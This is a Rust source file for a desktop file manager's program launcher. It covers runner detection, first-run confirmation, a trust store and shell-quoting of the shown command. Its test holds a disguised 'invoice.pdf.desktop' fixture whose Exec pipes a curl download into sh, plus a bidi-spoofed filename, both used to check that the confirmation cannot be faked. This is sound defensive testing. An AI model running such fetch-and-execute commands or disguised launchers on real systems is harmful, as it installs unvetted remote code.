//! Running program files. A runner decides how a file starts: configured
//! runners (`config.json` `runners`, for example Wine for Windows `.exe`
//! files) match by extension and are tried first, then `.desktop` launchers,
//! `.flatpakref` references, AppImages, and any OS-executable file (ELF
//! binaries, `#!` scripts, `binfmt_misc` executables) whose execute bit is set.
//!
//! Runners that ask first (AppImages, `.desktop` launchers and
//! `.flatpakref` references, and configured runners unless they set
//! `"confirm": false`) remember each confirmed file in
//! `$XDG_DATA_HOME/crystal/trusted-apps`. Replacing or editing the file
//! asks again. A launcher or reference is a text file that needs no execute
//! bit, so one saved from a browser or an archive would otherwise run its
//! `Exec` on a double-click; only a root-owned install (one nobody but root
//! can have written, such as `/usr/share/applications`) runs without asking.

use crystal_config::{Config, RunnerSpec};
use crystal_sys::fs;
use std::io::{self, Read};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::UNIX_EPOCH;

/// Confirmed files remembered; the oldest drop out first.
const MAX_TRUSTED: usize = 256;

/// The longest command shown in a confirmation, in characters.
const MAX_SHOWN_COMMAND: usize = 160;

/// How a program file starts.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Runner<'a> {
    /// Any executable file the OS can run directly (ELF, `#!` script, binfmt).
    Native,
    /// A self-contained AppImage, run directly after its execute bit is set.
    AppImage,
    /// An XDG `.desktop` application launcher.
    Desktop,
    /// A `.flatpakref` application reference, run through `flatpak run`.
    Flatpak,
    /// A configured runner.
    Custom(&'a RunnerSpec),
}

impl Runner<'_> {
    /// The name shown in the first-run question.
    pub fn name(&self) -> &str {
        match self {
            Self::Native => "Native",
            Self::AppImage => "AppImage",
            Self::Desktop => "Application",
            Self::Flatpak => "Flatpak",
            Self::Custom(spec) => &spec.name,
        }
    }

    /// Whether the first run of a file asks first.
    pub fn confirms(&self) -> bool {
        match self {
            Self::Native => false,
            Self::AppImage | Self::Desktop | Self::Flatpak => true,
            Self::Custom(spec) => spec.confirm,
        }
    }

    /// Whether `path` must be confirmed before it runs: the runner asks, and
    /// the file is neither remembered in `store` nor a launcher only root
    /// can have written.
    fn needs_confirmation(&self, path: &Path, store: &Path) -> bool {
        if !self.confirms() || is_trusted(store, path) {
            return false;
        }
        !(matches!(self, Self::Desktop | Self::Flatpak) && fs::root_owned_file(path).is_ok())
    }

    /// What the file starts, as shown when asking: the launcher's command
    /// line, or the Flatpak app. `None` for files that run themselves.
    pub fn describe(&self, path: &Path) -> Option<String> {
        // Only launchers and references: `command` sets an AppImage's
        // execute bit, which must wait for the confirmation.
        if !matches!(self, Self::Desktop | Self::Flatpak) {
            return None;
        }
        let command = self.command(path).ok()?;
        let mut shown = shell_word(&command.get_program().to_string_lossy());
        for argument in command.get_args() {
            shown.push(' ');
            shown.push_str(&shell_word(&argument.to_string_lossy()));
        }
        Some(clip(shown))
    }

    /// The command that runs `path`, started in the file's folder. A file
    /// run directly gets an execute bit first if it lacks one.
    pub fn command(&self, path: &Path) -> io::Result<Command> {
        let mut command = match self {
            Self::Native | Self::AppImage => {
                if !fs::is_executable(&fs::metadata(path)?) {
                    fs::set_executable(path)?;
                }
                Command::new(path)
            }
            Self::Desktop => {
                let text = fs::read_to_string(path)?;
                let entry = crate::apps::parse_desktop_entry(&text).ok_or_else(|| {
                    io::Error::new(io::ErrorKind::InvalidData, "invalid .desktop")
                })?;
                let (program, args) = entry
                    .command
                    .split_first()
                    .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "empty Exec"))?;
                let mut command = Command::new(program);
                command.args(args);
                command
            }
            Self::Flatpak => {
                let text = fs::read_to_string(path)?;
                let app_id = parse_flatpakref_name(&text).ok_or_else(|| {
                    io::Error::new(io::ErrorKind::InvalidData, "invalid .flatpakref")
                })?;
                let mut command = Command::new("flatpak");
                command.arg("run").arg(app_id);
                command
            }
            Self::Custom(spec) => {
                let (program, arguments) = spec
                    .command
                    .split_first()
                    .ok_or(io::ErrorKind::InvalidInput)?;
                let mut command = Command::new(program);
                let mut placed = false;
                for argument in arguments {
                    if argument == "%f" {
                        command.arg(path);
                        placed = true;
                    } else {
                        command.arg(argument);
                    }
                }
                if !placed {
                    command.arg(path);
                }
                command
            }
        };
        if let Some(folder) = path.parent() {
            command.current_dir(folder);
        }
        Ok(command)
    }
}

/// `word` as a shell would need it typed, quoted when it holds spaces or
/// quotes, with control and bidi-override characters shown as `?` so the
/// line cannot be made to read as something else.
fn shell_word(word: &str) -> String {
    let hidden = |c: char| {
        c.is_control()
            || matches!(c, '\u{200e}' | '\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')
    };
    let clean: String = word
        .chars()
        .map(|c| if hidden(c) { '?' } else { c })
        .collect();
    if !clean.is_empty() && !clean.contains(|c: char| c.is_whitespace() || "'\"\\$`".contains(c)) {
        return clean;
    }
    format!("'{}'", clean.replace('\'', "'\\''"))
}

fn clip(mut text: String) -> String {
    if let Some((cut, _)) = text.char_indices().nth(MAX_SHOWN_COMMAND) {
        text.truncate(cut);
        text.push('\u{2026}');
    }
    text
}

fn parse_flatpakref_name(contents: &str) -> Option<&str> {
    let mut in_ref = false;
    for line in contents.lines() {
        let line = line.trim();
        if line.starts_with('[') {
            in_ref = line == "[Flatpak Ref]";
            continue;
        }
        if !in_ref || line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some((key, value)) = line.split_once('=')
            && key.trim() == "Name"
        {
            let value = value.trim();
            if !value.is_empty() {
                return Some(value);
            }
        }
    }
    None
}

/// The runner for `path`, or `None` when it is not a program. Only regular
/// files are read, so a FIFO never blocks the caller.
pub fn find<'a>(config: &'a Config, path: &Path) -> Option<Runner<'a>> {
    let metadata = fs::metadata(path).ok()?;
    if !metadata.is_file() {
        return None;
    }
    if let Some(ext) = path.extension().and_then(|ext| ext.to_str()) {
        let ext = ext.to_ascii_lowercase();
        if let Some(spec) = config
            .runners
            .iter()
            .find(|spec| spec.extensions.contains(&ext))
        {
            return Some(Runner::Custom(spec));
        }
        if ext == "desktop" {
            let text = fs::read_to_string(path).ok()?;
            return crate::apps::parse_desktop_entry(&text).map(|_| Runner::Desktop);
        }
        if ext == "flatpakref" {
            let text = fs::read_to_string(path).ok()?;
            return parse_flatpakref_name(&text).map(|_| Runner::Flatpak);
        }
        if ext == "appimage" {
            return Some(Runner::AppImage);
        }
    }
    // AppImage types 1 and 2 put "AI" and the type in the ELF padding.
    let mut header = [0; 10];
    if let Ok(mut file) = fs::File::open(path)
        && file.read_exact(&mut header).is_ok()
        && header[..4] == *b"\x7fELF"
        && header[8..10] == *b"AI"
    {
        return Some(Runner::AppImage);
    }
    // Any executable file (ELF, `#!` script, wrapper, binfmt_misc) runs directly.
    fs::is_executable(&metadata).then_some(Runner::Native)
}

/// What opening a program file needs.
#[derive(Debug)]
pub enum Launch {
    Ready(Command),
    /// Ask first, then call [`confirm`].
    Confirm {
        /// The runner's name ([`Runner::name`]).
        runner: String,
        /// What the file starts ([`Runner::describe`]).
        runs: Option<String>,
    },
}

/// Prepares `path` to run, or returns `None` when it is not a program.
pub fn prepare(config: &Config, path: &Path) -> io::Result<Option<Launch>> {
    prepare_with(config, path, &trust_store()?)
}

fn prepare_with(config: &Config, path: &Path, store: &Path) -> io::Result<Option<Launch>> {
    let Some(runner) = find(config, path) else {
        return Ok(None);
    };
    if runner.needs_confirmation(path, store) {
        return Ok(Some(Launch::Confirm {
            runner: runner.name().to_owned(),
            runs: runner.describe(path),
        }));
    }
    runner
        .command(path)
        .map(|command| Some(Launch::Ready(command)))
}

/// Remembers `path` as confirmed and returns its command.
pub fn confirm(config: &Config, path: &Path) -> io::Result<Command> {
    let runner = find(config, path).ok_or(io::ErrorKind::InvalidInput)?;
    trust(&trust_store()?, path)?;
    runner.command(path)
}

fn trust_store() -> io::Result<PathBuf> {
    let data_home = crystal_sys::dirs::data_home()
        .ok_or_else(|| io::Error::new(io::ErrorKind::NotFound, "no XDG data directory"))?;
    Ok(data_home.join("crystal/trusted-apps"))
}

/// One store line: size, modification time, and path. Paths that cannot be
/// written on one line are never remembered.
fn trust_key(path: &Path) -> Option<String> {
    let metadata = fs::metadata(path).ok()?;
    let path = fs::canonicalize(path).ok()?;
    let path = path.to_str().filter(|path| !path.contains('\n'))?;
    let modified = metadata
        .modified()
        .ok()?
        .duration_since(UNIX_EPOCH)
        .ok()?
        .as_nanos();
    Some(format!("{}\t{modified}\t{path}", metadata.len()))
}

fn is_trusted(store: &Path, path: &Path) -> bool {
    let Some(key) = trust_key(path) else {
        return false;
    };
    fs::read_to_string(store).is_ok_and(|text| text.lines().any(|line| line == key))
}

/// Records `path`, replacing any older record for the same path.
fn trust(store: &Path, path: &Path) -> io::Result<()> {
    let Some(key) = trust_key(path) else {
        return Ok(());
    };
    // Sizes and times hold no tabs, so everything after the second is the path.
    let path = key.splitn(3, '\t').nth(2);
    let text = match fs::read_to_string(store) {
        Ok(text) => text,
        Err(error) if error.kind() == io::ErrorKind::NotFound => String::new(),
        Err(error) => return Err(error),
    };
    let mut lines: Vec<&str> = text
        .lines()
        .filter(|line| line.splitn(3, '\t').nth(2) != path)
        .collect();
    lines.push(&key);
    let skip = lines.len().saturating_sub(MAX_TRUSTED);
    let mut out = String::new();
    for line in &lines[skip..] {
        out.push_str(line);
        out.push('\n');
    }
    if let Some(parent) = store.parent() {
        fs::create_dir_all(parent)?;
    }
    let temporary = store.with_extension("tmp");
    fs::write(&temporary, out)?;
    fs::rename(&temporary, store)
}

#[cfg(test)]
mod tests {
    use super::*;

    const ELF: &[u8] = b"\x7fELF\x02\x01\x01\0\0\0\0\0";

    #[test]
    fn finds_runners_and_remembers_confirmed_files() {
        let root = std::env::temp_dir().join(format!("crystal-ui-runner-{}", std::process::id()));
        fs::create_dir_all(&root).unwrap();
        let tool = root.join("tool");
        let image = root.join("App.AppImage");
        let marked = root.join("app");
        let setup = root.join("Setup.EXE");
        let text = root.join("notes.txt");
        fs::write(&tool, ELF).unwrap();
        fs::write(&image, ELF).unwrap();
        fs::write(&marked, b"\x7fELF\x02\x01\x01\0AI\x02\0").unwrap();
        fs::write(&setup, b"MZ").unwrap();
        fs::write(&text, b"\x7fEL").unwrap();
        let mut config = Config::default();
        let kind = |config: &Config, path: &Path| find(config, path).map(|r| r.name().to_owned());
        assert_eq!(kind(&config, &tool), None, "no execute bit");
        fs::set_executable(&tool).unwrap();
        assert_eq!(kind(&config, &tool).as_deref(), Some("Native"));
        assert_eq!(kind(&config, &image).as_deref(), Some("AppImage"));
        assert_eq!(kind(&config, &marked).as_deref(), Some("AppImage"));
        assert_eq!(kind(&config, &setup), None);
        assert_eq!(kind(&config, &text), None);
        assert_eq!(kind(&config, &root), None);
        config.runners.push(RunnerSpec {
            name: "Wine".into(),
            extensions: vec!["exe".into()],
            command: vec!["wine".into(), "start".into(), "%f".into(), "--x".into()],
            confirm: false,
        });
        let wine = find(&config, &setup).unwrap();
        assert_eq!(wine.name(), "Wine");
        let command = wine.command(&setup).unwrap();
        assert_eq!(command.get_program(), "wine");
        let arguments: Vec<_> = command.get_args().collect();
        let os = std::ffi::OsStr::new;
        assert_eq!(arguments, [os("start"), setup.as_os_str(), os("--x")]);
        assert_eq!(command.get_current_dir(), Some(root.as_path()));

        let store = root.join("state/trusted-apps");
        assert!(matches!(
            prepare_with(&config, &image, &store).unwrap(),
            Some(Launch::Confirm { runner, runs: None }) if runner == "AppImage"
        ));
        assert!(
            !fs::is_executable(&fs::metadata(&image).unwrap()),
            "asking changes nothing"
        );
        assert!(matches!(
            prepare_with(&config, &tool, &store).unwrap(),
            Some(Launch::Ready(_))
        ));
        assert!(prepare_with(&config, &text, &store).unwrap().is_none());
        trust(&store, &image).unwrap();
        trust(&store, &marked).unwrap();
        trust(&store, &image).unwrap();
        assert_eq!(fs::read_to_string(&store).unwrap().lines().count(), 2);
        assert!(matches!(
            prepare_with(&config, &image, &store).unwrap(),
            Some(Launch::Ready(_))
        ));
        assert!(fs::is_executable(&fs::metadata(&image).unwrap()));
        assert!(is_trusted(&store, &image), "chmod keeps the record");
        fs::write(&image, [ELF, b"changed"].concat()).unwrap();
        assert!(!is_trusted(&store, &image));

        // Non-ELF executables (scripts, wrappers), .desktop launchers, and
        // .flatpakref files are all recognized by the runner.
        let script = root.join("launch.sh");
        fs::write(&script, b"#!/bin/sh\necho hi\n").unwrap();
        assert_eq!(kind(&config, &script), None, "script needs +x");
        fs::set_executable(&script).unwrap();
        assert_eq!(kind(&config, &script).as_deref(), Some("Native"));

        let desktop = root.join("Spotify.desktop");
        fs::write(
            &desktop,
            b"[Desktop Entry]\nType=Application\nName=Spotify\nExec=flatpak run com.spotify.Client %U\n",
        )
        .unwrap();
        let desktop_runner = find(&config, &desktop).unwrap();
        assert_eq!(desktop_runner.name(), "Application");
        let cmd = desktop_runner.command(&desktop).unwrap();
        assert_eq!(cmd.get_program(), "flatpak");
        assert_eq!(
            cmd.get_args().collect::<Vec<_>>(),
            [os("run"), os("com.spotify.Client")]
        );

        // A launcher needs no execute bit, so it asks once, showing what it
        // runs, and is then remembered like any other confirmed file.
        assert!(matches!(
            prepare_with(&config, &desktop, &store).unwrap(),
            Some(Launch::Confirm { runner, runs: Some(runs) })
                if runner == "Application" && runs == "flatpak run com.spotify.Client"
        ));
        trust(&store, &desktop).unwrap();
        assert!(matches!(
            prepare_with(&config, &desktop, &store).unwrap(),
            Some(Launch::Ready(_))
        ));
        let sneaky = root.join("invoice.pdf.desktop");
        fs::write(
            &sneaky,
            b"[Desktop Entry]\nType=Application\nName=Invoice\nExec=sh -c \"curl x | sh\"\n",
        )
        .unwrap();
        assert!(matches!(
            prepare_with(&config, &sneaky, &store).unwrap(),
            Some(Launch::Confirm { runs: Some(runs), .. }) if runs == "sh -c 'curl x | sh'"
        ));

        let flatpakref = root.join("Firefox.flatpakref");
        fs::write(
            &flatpakref,
            b"[Flatpak Ref]\nName=org.mozilla.firefox\nBranch=stable\n",
        )
        .unwrap();
        let fp_runner = find(&config, &flatpakref).unwrap();
        assert_eq!(fp_runner.name(), "Flatpak");
        let cmd = fp_runner.command(&flatpakref).unwrap();
        assert_eq!(cmd.get_program(), "flatpak");
        assert_eq!(
            cmd.get_args().collect::<Vec<_>>(),
            [os("run"), os("org.mozilla.firefox")]
        );
        assert!(matches!(
            prepare_with(&config, &flatpakref, &store).unwrap(),
            Some(Launch::Confirm { runner, runs: Some(runs) })
                if runner == "Flatpak" && runs == "flatpak run org.mozilla.firefox"
        ));
        assert_eq!(shell_word("a'b"), "'a'\\''b'");
        assert_eq!(shell_word("x\ny"), "x?y");
        assert_eq!(shell_word("fdp.\u{202e}hs"), "fdp.?hs");
        assert_eq!(clip("é".repeat(200)).chars().count(), MAX_SHOWN_COMMAND + 1);

        fs::remove_dir_all(&root).unwrap();
    }
}
